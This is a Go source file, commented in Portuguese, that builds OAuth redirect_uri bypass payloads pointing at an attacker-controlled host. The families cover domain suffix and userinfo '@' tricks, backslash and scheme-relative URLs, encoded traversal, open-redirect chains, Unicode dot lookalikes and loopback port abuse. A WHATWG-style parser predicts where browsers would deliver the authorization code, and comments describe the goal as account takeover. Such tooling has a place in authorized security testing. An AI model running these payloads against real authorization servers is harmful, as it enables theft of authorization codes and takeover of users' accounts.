package main

import (
	"fmt"
	"net/url"
	"strings"
)

type mutacao struct {
	Familia string
	Idx     int
	Valor   string
	Nota    string
}

func (m mutacao) Slug() string { return fmt.Sprintf("%s/%d", m.Familia, m.Idx) }

var familiasConhecidas = []string{
	"dominio", "userinfo", "barra", "traversal",
	"param", "fragmento", "encoding", "unicode", "loopback",
}

func familiaValida(n string) bool {
	for _, f := range familiasConhecidas {
		if f == n {
			return true
		}
	}
	return false
}

func gerarMatriz(legit, evil, nonce, chain string, quais map[string]bool) []mutacao {
	u, err := url.Parse(legit)
	if err != nil || u.Host == "" {
		return nil
	}
	esq := u.Scheme
	host := u.Host
	hostname := u.Hostname()
	cb := "/oa/" + nonce + "/cb"
	legitBase := esq + "://" + host + u.EscapedPath()
	if u.EscapedPath() == "" {
		legitBase = esq + "://" + host + "/"
	}
	sepQuery := "?"
	if u.RawQuery != "" {
		legitBase += "?" + u.RawQuery
		sepQuery = "&"
	}
	portaOOB := "8000"
	if i := strings.LastIndexByte(evil, ':'); i > 0 && !strings.Contains(evil[i:], "]") {
		portaOOB = evil[i+1:]
	}

	var out []mutacao
	add := func(fam, valor, nota string) {
		if !quais[fam] {
			return
		}
		n := 0
		for _, m := range out {
			if m.Familia == fam {
				n++
			}
		}
		out = append(out, mutacao{Familia: fam, Idx: n + 1, Valor: valor, Nota: nota})
	}

	add("dominio", esq+"://"+hostname+"."+evil+cb,
		"sufixo de domínio: casa com HasPrefix(uri, esquema+\"://\"+host)")
	add("dominio", esq+"://oa."+host+u.EscapedPath(),
		"subdomínio do host legítimo: casa com validador que só confere o sufixo do domínio")
	add("dominio", esq+"://"+evil+u.EscapedPath(),
		"host do atacante com o caminho legítimo: casa com validador que só confere o path")
	add("dominio", "http://"+host+u.EscapedPath(),
		"downgrade de esquema: o mesmo destino em texto claro (o code viaja sem TLS)")
	add("dominio", esq+"://"+hostname+":1337"+u.EscapedPath(),
		"porta trocada: casa com validador que ignora a porta (outra origem)")

	add("userinfo", esq+"://"+host+"@"+evil+cb,
		"o host legítimo vira userinfo: net/url resolve o destino para o host do atacante")
	add("userinfo", esq+"://"+host+"%40"+evil+cb,
		"o mesmo com `@` percent-encoded: alguns validadores decodificam antes de comparar")
	add("userinfo", esq+"://"+host+"\\@"+evil+cb,
		"`\\@`: net/url vê o host do atacante, o WHATWG termina a autoridade no `\\` (divergência)")
	add("userinfo", esq+"://"+evil+"@"+host+u.EscapedPath(),
		"inverso: o atacante em userinfo e o host legítimo real — validador por `contains` passa")

	add("barra", "//"+evil+cb,
		"relativo ao esquema: o navegador completa com https:// e sai do host")
	add("barra", "/\\"+evil+cb,
		"`/\\`: caminho para net/url, autoridade para o WHATWG (Chrome navega para fora)")
	add("barra", esq+":/\\/\\"+evil+cb,
		"esquema com barras invertidas: os parsers especiais toleram e normalizam")
	add("barra", "\\\\"+evil+cb,
		"UNC: `\\\\host` vira `//host` nos parsers que normalizam barra invertida")
	add("barra", esq+":///"+evil+cb,
		"três barras: autoridade vazia, o host cai no primeiro segmento do caminho")

	add("traversal", legitBase+"/../../oa/"+nonce+"/cb",
		"`..` depois do caminho registrado: passa no HasPrefix e normaliza para outro caminho")
	add("traversal", legitBase+"/%2e%2e/%2e%2e/oa/"+nonce+"/cb",
		"`..` percent-encoded: o validador não decodifica, o servidor decodifica")
	add("traversal", legitBase+"%2f..%2f..%2foa%2f"+nonce+"%2fcb",
		"barras encodadas: para o validador é UM segmento, para o servidor são cinco")
	add("traversal", legitBase+"/",
		"barra final: comparação por igualdade exata falha, comparação por prefixo passa")
	add("traversal", legitBase+"/..;/oa/"+nonce+"/cb",
		"`..;/`: parâmetro de caminho do Tomcat/Spring, descartado só na normalização")

	add("param", legitBase+sepQuery+"next="+esq+"://"+evil+cb,
		"parâmetro aberto no próprio callback: allowlist correta + open redirect = ATO")
	add("param", legitBase+sepQuery+"redirect_uri="+esq+"://"+evil+cb,
		"segundo redirect_uri no callback: alguns RP repassam o parâmetro que receberam")
	if chain != "" {
		alvo := esq + "://" + host + chain
		add("param", alvo+"//"+evil+cb,
			"cadeia declarada em -chain com destino relativo ao esquema")
		add("param", alvo+esq+"://"+evil+cb,
			"cadeia declarada em -chain com destino absoluto")
	}

	add("fragmento", legitBase+"#@"+evil+"/",
		"fragmento com `@`: inócuo para o AS, muda a origem em parsers que o consideram")
	add("fragmento", esq+"://"+evil+cb+"#"+legitBase,
		"o legítimo dentro do fragmento: validador por `contains` acha o que procura")
	add("fragmento", esq+"://"+host+"%23@"+evil+cb,
		"`#` encodado antes do `@`: decodificação em ordem diferente troca o host")

	add("encoding", esq+"://"+host+"%2f%2f"+evil+cb,
		"`%2f%2f` no host: uma decodificação a mais e a autoridade termina antes")
	add("encoding", esq+"://"+host+"%252f%252f"+evil+cb,
		"duplo encoding: sobrevive a um decode e vira `%2f%2f` no segundo")
	add("encoding", esq+"://"+host+"%5c"+evil+cb,
		"`%5c` é `\\`: barra invertida encodada no meio da autoridade")
	add("encoding", esq+"://"+host+"%09."+evil+cb,
		"TAB encodado: alguns parsers descartam whitespace e emendam os rótulos")
	add("encoding", esq+"://"+host+"%00."+evil+cb,
		"byte nulo: trunca o host em parser escrito em C, não trunca em Go")

	add("unicode", esq+"://"+host+"。"+evil+cb,
		"U+3002 (。) é separador de rótulo no IDNA: o navegador lê `host.evil`")
	add("unicode", esq+"://"+host+"｡"+evil+cb,
		"U+FF61 (｡) idem, meia-largura")
	add("unicode", esq+"://"+host+"．"+evil+cb,
		"U+FF0E (．) ponto de largura total, mapeado para `.` pelo UTS-46")
	add("unicode", esq+"://"+host+"／"+evil+cb,
		"U+FF0F (／) barra de largura total: o UTS-46 mapeia para `/` e a autoridade termina")

	add("loopback", "http://127.0.0.1:"+portaOOB+cb,
		"RFC 8252 §7.3: AS que implementa o loophole de loopback aceita QUALQUER porta")
	add("loopback", "http://localhost:"+portaOOB+cb,
		"o mesmo por nome — e `localhost` pode resolver para outra coisa na máquina da vítima")
	add("loopback", "http://[::1]:"+portaOOB+cb,
		"o mesmo em IPv6, que muitos validadores de loopback esquecem")

	return out
}

type destino struct {
	Go       string
	Whatwg   string
	Divergiu bool
	Relativo bool
	ErrGo    string
}

func (d destino) String() string {
	if d.Divergiu {
		return d.Go + " (net/url) × " + d.Whatwg + " (navegador)"
	}
	if d.Go == "" {
		return d.Whatwg
	}
	return d.Go
}

func analisarDestino(raw, baseHost string) destino {
	d := destino{}
	u, err := url.Parse(raw)
	switch {
	case err != nil:
		d.ErrGo = err.Error()
	case u.Host != "":
		d.Go = strings.ToLower(u.Host)
	default:
		d.Go = strings.ToLower(baseHost)
		d.Relativo = true
	}
	d.Whatwg = hostWhatwg(raw, baseHost)
	d.Divergiu = d.Go != d.Whatwg
	return d
}

func ehEsquema(s string) bool {
	for i := 0; i < len(s); i++ {
		c := s[i]
		ok := (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')
		if i > 0 {
			ok = ok || (c >= '0' && c <= '9') || c == '+' || c == '-' || c == '.'
		}
		if !ok {
			return false
		}
	}
	return len(s) > 0
}

func esquemaEspecial(s string) bool {
	switch s {
	case "", "http", "https", "ws", "wss", "ftp", "file":
		return true
	}
	return false
}

func hostWhatwg(raw, baseHost string) string {
	s := strings.Map(func(r rune) rune {
		if r == '\t' || r == '\n' || r == '\r' {
			return -1
		}
		return r
	}, strings.Trim(raw, " \t\n\r\x00\x0b\x0c"))

	esq, rest := "", s
	for i := 0; i < len(s); i++ {
		c := s[i]
		if c == ':' {
			if ehEsquema(s[:i]) {
				esq = strings.ToLower(s[:i])
				rest = s[i+1:]
			}
			break
		}
		if !((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') ||
			c == '+' || c == '-' || c == '.') {
			break
		}
	}
	especial := esquemaEspecial(esq)

	i, barras := 0, 0
	for i < len(rest) && (rest[i] == '/' || (especial && rest[i] == '\\')) {
		barras++
		i++
	}
	switch {
	case esq == "" && barras < 2:
		return strings.ToLower(baseHost)
	case esq != "" && !especial && barras < 2:
		return ""
	}

	j := i
	for j < len(rest) {
		c := rest[j]
		if c == '/' || c == '?' || c == '#' || (especial && c == '\\') {
			break
		}
		j++
	}
	auth := rest[i:j]
	if k := strings.LastIndexByte(auth, '@'); k >= 0 {
		auth = auth[k+1:]
	}
	if auth == "" {
		return strings.ToLower(baseHost)
	}
	return normalizarHostWhatwg(auth)
}

func normalizarHostWhatwg(h string) string {
	if dec, err := url.PathUnescape(h); err == nil {
		h = dec
	}
	h = strings.NewReplacer(
		"。", ".",
		"｡", ".",
		"．", ".",
		"／", "/",
		"＼", "\\",
	).Replace(h)
	for _, c := range []string{"/", "\\", "?", "#", "\x00"} {
		if k := strings.Index(h, c); k >= 0 {
			h = h[:k]
		}
	}
	return strings.ToLower(h)
}

func escQuery(s string) string {
	const hexd = "0123456789ABCDEF"
	var b strings.Builder
	for i := 0; i < len(s); i++ {
		c := s[i]
		if (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
			c == '-' || c == '.' || c == '_' || c == '~' {
			b.WriteByte(c)
			continue
		}
		b.WriteByte('%')
		b.WriteByte(hexd[c>>4])
		b.WriteByte(hexd[c&0x0f])
	}
	return b.String()
}

func trocarParam(raw, nome, valor string) string {
	novo := nome + "=" + escQuery(valor)
	if raw == "" {
		return novo
	}
	pares := strings.Split(raw, "&")
	achou := false
	for i, p := range pares {
		k := p
		if j := strings.IndexByte(p, '='); j >= 0 {
			k = p[:j]
		}
		if k == nome {
			pares[i] = novo
			achou = true
		}
	}
	if !achou {
		pares = append(pares, novo)
	}
	return strings.Join(pares, "&")
}

func removerParam(raw, nome string) string {
	if raw == "" {
		return ""
	}
	var keep []string
	for _, p := range strings.Split(raw, "&") {
		k := p
		if j := strings.IndexByte(p, '='); j >= 0 {
			k = p[:j]
		}
		if k != nome {
			keep = append(keep, p)
		}
	}
	return strings.Join(keep, "&")
}

func pegarParam(raw, nome string) string {
	for _, p := range strings.Split(raw, "&") {
		k, v := p, ""
		if j := strings.IndexByte(p, '='); j >= 0 {
			k, v = p[:j], p[j+1:]
		}
		if k == nome {
			if d, err := url.QueryUnescape(v); err == nil {
				return d
			}
			return v
		}
	}
	return ""
}

func temParam(raw, nome string) bool {
	for _, p := range strings.Split(raw, "&") {
		k := p
		if j := strings.IndexByte(p, '='); j >= 0 {
			k = p[:j]
		}
		if k == nome {
			return true
		}
	}
	return false
}
